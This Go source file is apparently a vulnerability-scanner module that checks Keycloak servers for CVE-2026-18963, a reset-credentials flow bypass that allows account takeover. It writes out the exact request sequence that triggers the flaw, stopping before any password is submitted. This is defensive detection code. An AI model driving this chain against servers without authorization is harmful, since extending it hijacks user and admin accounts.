package vuln

import (
	"context"
	"fmt"
	"net/url"
	"regexp"
	"strings"

	"github.com/hakanyavuz/keyclohack/internal/httpclient"
	"github.com/hakanyavuz/keyclohack/internal/model"
	"github.com/hakanyavuz/keyclohack/internal/module"
)

// cve202618963Info describes the CVE-2026-18963 reset-credentials flow bypass.
func cve202618963Info() module.Info {
	return module.Info{
		ID:       "core-cve-2026-18963",
		Name:     "CVE-2026-18963: unauthenticated account takeover via reset-credentials flow bypass",
		Severity: model.Critical,
		Category: "cve",
		CVEs:     []string{"CVE-2026-18963"},
		CVSS:     9.1,
		Affected: []string{">=26.0.0 <26.4.15", ">=26.5.0 <26.6.6", ">=26.7.0 <26.7.2"},
		Tags:     []string{"keycloak", "cve", "cve2026", "auth", "account-takeover", "reset-password"},
		Description: "The reset-credentials flow of affected Keycloak 26.x releases can be driven to the " +
			"update-password required action without possession of the emailed action token. An unauthenticated " +
			"attacker can therefore force a password reset for any account and take it over.",
		Impact: "An unauthenticated remote attacker can take over any local account that has password " +
			"recovery enabled, including administrative accounts of the realm.",
		Remediation: "Upgrade to Keycloak 26.4.15, 26.6.6, 26.7.2 or any later release (26.8.0+). If an " +
			"immediate upgrade is impossible, disable Forgot password in every realm (Realm Settings > Login) " +
			"and require password changes through an authenticated channel.",
		References: []string{
			"https://nvd.nist.gov/vuln/detail/CVE-2026-18963",
			"https://github.com/advisories/GHSA-4gv3-mc9p-5wqc",
			"https://github.com/keycloak/keycloak/security/advisories/GHSA-6qm4-x97f-55fh",
			"https://github.com/keycloak/keycloak/issues/51833",
			"https://github.com/keycloak/keycloak/pull/51844",
			"https://www.pruva.dev/reproductions/REPRO-2026-00337",
		},
		Authors: []string{"keyclohack"},
		Source:  "native",
	}
}

type cve202618963 struct{ module.Base }

func newCVE202618963() *cve202618963 {
	return &cve202618963{Base: module.NewBase(cve202618963Info())}
}

type chainResult int

const (
	chainInconclusive chainResult = iota
	chainSafe
	chainAffected
)

type chainOutcome struct {
	result      chainResult
	reason      string
	detail      string
	executions  string
	resp        *httpclient.Response
	clientIssue bool
}

var (
	sessionPollRe = regexp.MustCompile(`(?i)startSessionPolling\(\s*['"]([^'"]+)`)
	sessionExecRe = regexp.MustCompile(`(?i)[?&]execution=([a-f0-9-]+)`)
)

// Run exercises the safe check path of the public CVE-2026-18963 proof of
// concept. It never submits a password, never uses a resolving identifier and
// never asks the server to send mail.
func (m *cve202618963) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil {
		return nil, nil
	}
	realm := tc.Realm()
	client := tc.Fork()
	if client == nil {
		client = tc.HTTP
	}
	if client == nil {
		return nil, nil
	}
	fl := newFlow(ctx, client)
	issuer, authEP := "", ""
	if d := tc.Target.Discovery(realm); d != nil {
		issuer = strings.TrimRight(d.Issuer, "/")
		authEP = d.AuthorizationEndpoint
	}
	if issuer == "" || authEP == "" {
		resp, err := fl.get(tc.Target.WellKnownURL(realm), true)
		if err != nil || resp.Status != 200 {
			return m.tentative(tc, nil, "the OIDC discovery document was not reachable")
		}
		var doc map[string]any
		if err := jsonDecode(resp.Body, &doc); err != nil {
			return m.tentative(tc, resp, "the OIDC discovery document is not JSON")
		}
		issuer, _ = doc["issuer"].(string)
		authEP, _ = doc["authorization_endpoint"].(string)
		issuer = strings.TrimRight(issuer, "/")
	}
	if authEP == "" {
		return m.tentative(tc, nil, "the realm has no OIDC authorization endpoint")
	}
	if issuer == "" {
		issuer = strings.TrimRight(tc.Target.URL("/realms/"+realm), "/")
	}
	redirectURI := issuer + "/account/"
	var last *chainOutcome
	for _, clientID := range clientCandidates(tc, "account") {
		if fl.remaining() < 5 {
			break
		}
		out := m.chain(fl, authEP, redirectURI, clientID)
		last = &out
		switch out.result {
		case chainAffected:
			return m.affected(tc, &out)
		case chainSafe:
			return nil, nil
		}
		if !out.clientIssue {
			break
		}
	}
	reason := "the reset-credentials flow could not be exercised"
	var lastResp *httpclient.Response
	if last != nil {
		if last.reason != "" {
			reason = last.reason
		}
		lastResp = last.resp
	}
	return m.tentative(tc, lastResp, reason)
}

// chain drives one reset-credentials attempt. It is bounded by the flow request
// budget (the caller checks the remaining budget before starting a chain).
func (m *cve202618963) chain(fl *checkFlow, authEP, redirectURI, clientID string) chainOutcome {
	_, challenge := pkceS256()
	query := url.Values{
		"client_id":             {clientID},
		"redirect_uri":          {redirectURI},
		"response_type":         {"code"},
		"scope":                 {"openid"},
		"state":                 {randState()},
		"code_challenge":        {challenge},
		"code_challenge_method": {"S256"},
	}
	login, err := fl.get(authEP+"?"+query.Encode(), true)
	if err != nil {
		return chainOutcome{result: chainInconclusive, reason: "authorization request failed: " + err.Error()}
	}
	if login.Status != 200 {
		return chainOutcome{
			result:      chainInconclusive,
			reason:      fmt.Sprintf("authorization request for client %q returned HTTP %d", clientID, login.Status),
			resp:        login,
			clientIssue: true,
		}
	}
	if looksLikeAuthError(login.Text()) {
		return chainOutcome{
			result:      chainInconclusive,
			reason:      fmt.Sprintf("client %q rejected the authorization request", clientID),
			resp:        login,
			clientIssue: true,
		}
	}
	resetURL := findResetLink(login.Text(), login.URL)
	if resetURL == "" {
		return chainOutcome{
			result: chainInconclusive,
			reason: "the login page exposes no reset-credentials link, so Forgot password is disabled or the theme hides it",
			resp:   login,
		}
	}
	resetResp, err := fl.get(resetURL, true)
	if err != nil {
		return chainOutcome{result: chainInconclusive, reason: "reset-credentials page request failed: " + err.Error(), resp: login}
	}
	if resetResp.Status != 200 {
		return chainOutcome{result: chainInconclusive, reason: fmt.Sprintf("reset-credentials page returned HTTP %d", resetResp.Status), resp: resetResp}
	}
	resetAction, hiddenFields := formAction(firstForm(resetResp.Text()), resetResp.Text(), resetResp.URL)
	if resetAction == "" {
		return chainOutcome{result: chainInconclusive, reason: "the reset-credentials page has no form action (theme mismatch)", resp: resetResp}
	}
	hiddenFields.Set("tryAnotherWay", "on")
	selector, err := fl.postForm(resetAction, hiddenFields, true)
	if err != nil {
		return chainOutcome{result: chainInconclusive, reason: "tryAnotherWay request failed: " + err.Error(), resp: resetResp}
	}
	if selector.Status != 200 {
		return chainOutcome{result: chainInconclusive, reason: fmt.Sprintf("the tryAnotherWay request returned HTTP %d", selector.Status), resp: selector}
	}
	selectorAction, _ := formAction(firstForm(selector.Text()), selector.Text(), selector.URL)
	if selectorAction == "" {
		return chainOutcome{result: chainInconclusive, reason: "the authenticator-selection page has no form action (theme mismatch)", resp: selector}
	}
	exec3 := executionID(selectorAction)
	// Only the username field is submitted here. Including the hidden
	// authenticationExecution field changes the flow semantics on 26.x and
	// would hide the defect (verified against a live 26.3.1 instance).
	username := canaryIdentifier()
	usernameResp, err := fl.postForm(selectorAction, url.Values{"username": {username}}, true)
	if err != nil {
		return chainOutcome{result: chainInconclusive, reason: "canary username submission failed: " + err.Error(), resp: selector}
	}
	// Some 26.x themes render a polling page after the username step and
	// require GET /login-actions/restart (startSessionPolling) before the
	// original reset URL re-renders the selector. Without this step the pivot
	// would look patched (false negative).
	if poll := startSessionPollingPath(usernameResp.Text()); poll != "" {
		if _, err := fl.get(resolveURL(usernameResp.URL, poll), true); err != nil && err != errFlowBudget {
			return chainOutcome{result: chainInconclusive, reason: "session restart request failed: " + err.Error(), resp: usernameResp}
		}
	}
	reentry, err := fl.get(resetURL, true)
	if err != nil {
		return chainOutcome{result: chainInconclusive, reason: "re-entry request failed: " + err.Error(), resp: selector}
	}
	if reentry.Status != 200 {
		return chainOutcome{result: chainInconclusive, reason: fmt.Sprintf("re-entry returned HTTP %d", reentry.Status), resp: reentry}
	}
	reentryAction, _ := formAction(firstForm(reentry.Text()), reentry.Text(), reentry.URL)
	if reentryAction == "" {
		return chainOutcome{
			result: chainSafe,
			reason: "re-entry rendered no authenticator-selection form",
			detail: "the stale selector note was not honoured; the empty-POST step was never needed",
			resp:   reentry,
		}
	}
	exec6 := executionID(reentryAction)
	executions := fmt.Sprintf("selector_execution=%s reentry_execution=%s", exec3, exec6)
	if !strings.Contains(strings.ToLower(reentryAction), "reset-credentials") {
		// A theme/flow difference sent the browser back to the login handler
		// instead of the reset-credentials handler. Posting there can never prove
		// or disprove the vulnerability, so do not call the instance safe.
		return chainOutcome{
			result:     chainInconclusive,
			reason:     "the re-entry page pointed at the login handler instead of the reset-credentials handler, so the decisive step could not be exercised",
			executions: executions,
			resp:       reentry,
		}
	}
	advanced, err := fl.postForm(reentryAction, url.Values{}, false)
	if err != nil {
		if err == errFlowBudget {
			return chainOutcome{result: chainInconclusive, reason: "request budget exhausted before the decisive step", resp: reentry}
		}
		return chainOutcome{result: chainInconclusive, reason: "empty selector POST failed: " + err.Error(), resp: reentry}
	}
	switch {
	case advanced.Status == 400:
		return chainOutcome{
			result:     chainAffected,
			reason:     "the reset-email handler ran without an action token and without a resolving user",
			detail:     "empty POST to the re-rendered selector action returned HTTP 400, which on affected builds means the ResetCredentialEmail handler executed with no action token and no resolving user (no password was submitted)",
			executions: executions,
			resp:       advanced,
		}
	case advanced.Status >= 300 && advanced.Status < 400 && advanced.Location() != "":
		location := resolveURL(advanced.URL, advanced.Location())
		page, err := fl.get(location, true)
		if err != nil {
			return chainOutcome{result: chainInconclusive, reason: "the required-action redirect could not be followed", resp: advanced}
		}
		if hasPasswordInput(page.Text()) {
			return chainOutcome{
				result:     chainAffected,
				reason:     "the flow advanced to the update-password required action without an emailed token",
				detail:     "the empty selector POST was redirected to a set-password form, proving the reset-credentials flow advanced without the emailed action token (the scanner stopped before any password input)",
				executions: executions,
				resp:       advanced,
			}
		}
		return chainOutcome{
			result:     chainInconclusive,
			reason:     "the stale selector POST produced a redirect but no set-password form (leak without UPDATE_PASSWORD); this is not clean",
			executions: executions,
			resp:       advanced,
		}
	default:
		return chainOutcome{
			result:     chainInconclusive,
			reason:     fmt.Sprintf("the stale selector POST returned HTTP %d without reaching UPDATE_PASSWORD (leak without confirmation); this is not clean", advanced.Status),
			executions: executions,
			resp:       advanced,
		}
	}
}

// formAction returns the absolute form action and its hidden fields, falling
// back to the theme kcContext loginAction for single page application themes.
func formAction(form *htmlForm, body, pageURL string) (string, url.Values) {
	fields := url.Values{}
	if form != nil {
		for name, value := range form.Hidden {
			fields.Set(name, value)
		}
		if strings.TrimSpace(form.Action) != "" {
			return resolveURL(pageURL, form.Action), fields
		}
	}
	return findLoginAction(body, pageURL), fields
}

func executionID(rawURL string) string {
	m := sessionExecRe.FindStringSubmatch(rawURL)
	if len(m) != 2 {
		return "-"
	}
	return m[1]
}

func startSessionPollingPath(body string) string {
	m := sessionPollRe.FindStringSubmatch(body)
	if len(m) != 2 {
		return ""
	}
	return htmlUnescape(m[1])
}

func htmlUnescape(s string) string {
	return strings.NewReplacer("&amp;", "&", "&#38;", "&").Replace(s)
}

func looksLikeAuthError(body string) bool {
	lower := strings.ToLower(body)
	for _, marker := range []string{"invalid parameter: redirect_uri", "invalid parameter: client_id", "client not found", "invalid_client"} {
		if strings.Contains(lower, marker) {
			return true
		}
	}
	return false
}

func (m *cve202618963) affected(tc *module.Context, out *chainOutcome) ([]*model.Finding, error) {
	f := tc.NewFinding(m.Info())
	f.Realm = tc.Realm()
	f.Confidence = model.Certain
	attachEvidence(f, out.resp)
	if out.detail != "" {
		f.Evidence = out.detail
	} else {
		f.Evidence = out.reason
	}
	if out.executions != "" {
		f.Evidence += " (" + out.executions + ")"
	}
	return []*model.Finding{f}, nil
}

// tentative reports a version-correlated HIGH finding when the active check was
// inconclusive but the detected version sits inside an affected range. It never
// fires when the active check concluded that the target is safe.
func (m *cve202618963) tentative(tc *module.Context, resp *httpclient.Response, reason string) ([]*model.Finding, error) {
	affected, known := tc.Affected(m.Info())
	if !known || !affected {
		return nil, nil
	}
	info := m.Info()
	info.Name = "CVE-2026-18963: version inside affected range (active check inconclusive)"
	info.Severity = model.High
	f := tc.NewFinding(info)
	f.Realm = tc.Realm()
	f.Confidence = model.Tentative
	f.Endpoint = tc.Target.WellKnownURL(tc.Realm())
	f.Evidence = "detected Keycloak " + tc.Target.VersionString() + " is inside the affected range for CVE-2026-18963, " +
		"but the active safe check was inconclusive: " + reason
	attachEvidence(f, resp)
	return []*model.Finding{f}, nil
}
